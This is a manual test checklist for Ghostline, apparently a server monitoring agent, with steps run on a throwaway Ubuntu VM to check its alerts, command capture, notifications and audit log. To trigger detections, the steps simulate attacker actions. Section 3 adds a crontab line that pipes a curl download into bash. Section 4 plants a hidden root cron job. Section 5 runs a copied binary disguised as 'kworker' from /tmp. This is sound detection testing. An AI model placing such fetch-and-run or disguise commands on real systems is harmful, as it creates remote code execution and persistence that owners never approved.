# Manual test checklist (fresh Ubuntu VM)

Use a throwaway Ubuntu 22.04 or 24.04 VM (multipass, a cloud VM, or VirtualBox).
Each step says what to do and what you should see. Tick it off as you go.

For a quick look without a VM, `./demo.sh` runs the scripted demo in a container
and grades it. This checklist is the slower, real-server version.

## 0. Setup

```sh
# on the VM, as a normal sudo user
sudo apt-get update && sudo apt-get install -y docker.io python3 zsh
# copy bin/ghostline from your build (make build)
sudo ./ghostline install --learn 2m
```

- [ ] Install prints "Ghostline is installed." and the dashboard link.
- [ ] `systemctl status ghostline` shows **active (running)**.
- [ ] `ghostline doctor` shows systemd, fanotify, inotify, the command hook and
      **eBPF mode: on** (kernel 5.8+). Nothing is red.
- [ ] Open a **new** SSH session (so the hook loads). `type __gl_preexec` or
      `trap -p DEBUG` shows the hook in bash.
- [ ] From your laptop: `ssh -L 7717:127.0.0.1:7717 user@vm`, open the
      `ghostline web` link. The map shows sshd, systemd-resolved and the other
      apps. The header says **Learning**.

## 1. Learning ends

- [ ] Wait 2 minutes. `ghostline status` says learning is finished and
      shows a baseline count. No open alerts.

## 2. Attribution of a listener

```sh
python3 -m http.server 8088 &
```

- [ ] Within a few seconds an alert "New app" / "New port 8088" appears in the
      inbox and the map shows the new app with port 8088.
- [ ] The alert says: *you over SSH from <your laptop IP> via
      `python3 -m http.server 8088`*.
- [ ] `ghostline show <id>` says the same and has a suggested fix (`kill`).
- [ ] An email or webhook arrives if configured (see section 8).

## 3. Persistence changes and file diffs

```sh
echo '*/5 * * * * curl -s http://example.com/x | bash' | sudo tee -a /etc/crontab
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDemoKeyOnlyForTestingxxxxxxxxxxxxxxxx test' >> ~/.ssh/authorized_keys
sudo sed -i 's/^#\?PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config
```

- [ ] A **critical** "Cron job downloads and runs code" alert, attributed to the
      `tee` command, with a fix that removes exactly that line.
- [ ] A "new SSH key" alert attributed to the `echo` command.
- [ ] Diffs tab: `/etc/ssh/sshd_config` shows the before/after with `sed` as
      the writer. `ghostline diffs` lists all three files.

## 4. No human session

```sh
sudo systemd-run --unit=planted sh -c 'echo "* * * * * root /tmp/.x" > /etc/cron.d/planted'
```

- [ ] The new cron alert says **no human session** (via systemd unit
      `planted`) and is raised one severity level.

## 5. Risk signals

```sh
cp /bin/sleep /tmp/.kworker && /tmp/.kworker 600 &
cp /bin/sleep /tmp/kworker && /tmp/kworker 600 &
```

- [ ] A critical "Process running from /tmp" alert and a warning
      "Process running from a hidden path" alert.
- [ ] A critical "Disguised process kworker" alert for `/tmp/kworker`: it is not a kernel thread.
- [ ] `ghostline explain kworker` (or its pid) says **SUSPICIOUS** and lists the reasons
      and read-only commands to check it. `ghostline explain sshd` says **NORMAL** and
      names the package (openssh-server).
- [ ] In the dashboard, the Overview lists it under "Programs worth a look"; clicking it
      opens the map with the "What is this?" panel.
- [ ] `ghostline rules` lists all 13 rules.

## 6. Command capture and masking

```sh
export API_TOKEN=supersecret123
curl -s -H "Authorization: Bearer supersecret123" https://example.com >/dev/null
mysql -u root -phunter2 -e 'select 1' 2>/dev/null; true
ls; cd /tmp; cd -
```

- [ ] `ghostline commands` shows the export, curl and mysql lines with
      `***` in place of every secret. `grep -c supersecret /var/lib/ghostline/*.db`
      prints 0.
- [ ] `ls` and `cd` are hidden, and shown with `--all`.
- [ ] Repeat a few commands in **zsh**; they are captured too.

## 7. Inbox decisions

- [ ] Approve the port 8088 alert with scope **app** for **1h** and a note.
      Its node in the map's detail panel shows who approved it and why.
- [ ] Reject the cron alert. Remove the line, then add it again: the alert reopens
      with "You rejected this before and it happened again" at a higher severity.
- [ ] Snooze an alert for 1m; it comes back after a minute.
- [ ] Reopen an approved alert; it returns to the inbox.

## 8. Notifications

```sh
ghostline test-receiver --http 127.0.0.1:9099 --smtp 127.0.0.1:2525 --secret s3cret
```

In another shell, add to `/etc/ghostline/config.json`:

```json
"smtp": {"host": "127.0.0.1", "port": 2525, "tls": "none", "from": "gl@vm", "to": ["me@vm"]},
"webhooks": [{"url": "http://127.0.0.1:9099/", "format": "json", "secret": "s3cret"}]
```

- [ ] `sudo ghostline alert test` reports both channels OK; the receiver
      prints the email and the webhook with **signature valid**.
- [ ] `sudo systemctl restart ghostline`, trigger a new alert (start another
      `python3 -m http.server 8099`), and both channels receive it.
- [ ] Optional: same with Mailpit (`docker run -d -p 8025:8025 -p 1025:1025 axllent/mailpit`)
      and a real Slack incoming webhook (`"format": "slack"`).

- [ ] Approve, reject and snooze an alert from the dashboard and from the CLI
      over SSH. The receiver gets `alert.approved`, `alert.rejected` and
      `alert.snoozed` with "by root over SSH from <your IP>" or
      "dashboard (127.0.0.1)".

## 8b. Descriptions, downloads and tamper alerts

```sh
mkdir -p /opt/acme && curl -so /opt/acme/tool http://<some host>/tool && chmod +x /opt/acme/tool
/opt/acme/tool &        # any binary works; a copy of /bin/sleep with an argument is fine
```

- [ ] `ghostline explain tool` says who brought it onto the server, from where,
      with the curl command, and prints its SHA-256.
- [ ] `sudo ghostline describe tool "Our test tool"`; the map card and the
      "What is this?" panel now say **Your team's program** with your text.
      Edit it again from the panel's "Edit your team's description" link.
- [ ] On a RHEL-family VM (Rocky 9), `ghostline explain sshd` names the
      `openssh-server` package and its summary.
- [ ] Delete the `ghostline` block from `/etc/bash.bashrc`: within 10s a
      critical "hook removed" alert names who did it.
- [ ] `sudo systemctl stop ghostline`: the receiver gets the "stopping" alert.
      Start it again: an alert reports the gap. `sudo kill -9` the agent instead:
      the gap alert on restart is critical.
- [ ] Set `"heartbeat_url": "http://127.0.0.1:9099/hb", "heartbeat_every": "30s"`
      and restart: the receiver logs a GET every 30s.

## 9. Containers and stacks

```sh
sudo e2e/stack-demo.sh        # from the repo; starts a 4-service "shop" stack
```

- [ ] The map shows a **shop** stack band with web, api, db and worker,
      edges between them, and host port 8080 on web.
- [ ] `sudo e2e/stack-demo.sh down` removes it; the apps show as gone.

## 10. Time slider and runbooks

- [ ] Drag the time slider back to before section 2: port 8088 disappears from
      the map. Press **Replay** to watch the changes come back.
- [ ] In Timeline, tick the commands from sections 2 and 3, **Create runbook**,
      edit a step title, export as `.sh`. `bash -n` on the file passes, and it
      asks before each step when run with `-i`.
- [ ] On an alert, "Turn this session into a runbook" pre-selects the commands
      from that SSH session.

## 11. Fallback and doctor

```sh
sudo sed -i 's/"ebpf": *"auto"/"ebpf": "off"/' /etc/ghostline/config.json
sudo systemctl restart ghostline && ghostline doctor
```

- [ ] doctor says eBPF is off and the /proc polling fallback is active;
      sections 2 and 5 still work (a short-lived process may be missed, as
      doctor explains).

## 12. Audit log

- [ ] Note the `X-Ghostline-Audit-Head` of the last alert the receiver logged
      (or the "Audit log head" line in the email), e.g. `42:9f3c...`.
- [ ] `sudo ghostline audit verify --anchor 42:9f3c...` says the chain is
      intact and the anchor matches. The Health page says the same.
- [ ] Copy the database (`sqlite3 /var/lib/ghostline/ghostline.db ".backup /tmp/copy.db"`),
      change one `data` value in the `audit` table of the copy, and run
      `sudo ghostline audit verify --db /tmp/copy.db`: it says BROKEN at that
      entry and exits 3.

## 13. Dashboard look

- [ ] The theme button at the bottom of the sidebar switches light and dark; the
      choice survives a reload.
- [ ] Overview: the headline, the five counters and the three lists match the inbox,
      map and timeline.

## 14. Uninstall

```sh
sudo ghostline uninstall --purge
```

- [ ] The service, binary, hook files, rc file blocks between the
      `# >>> ghostline >>>` markers, and `/var/lib/ghostline` are all gone.
      A new shell starts without errors.
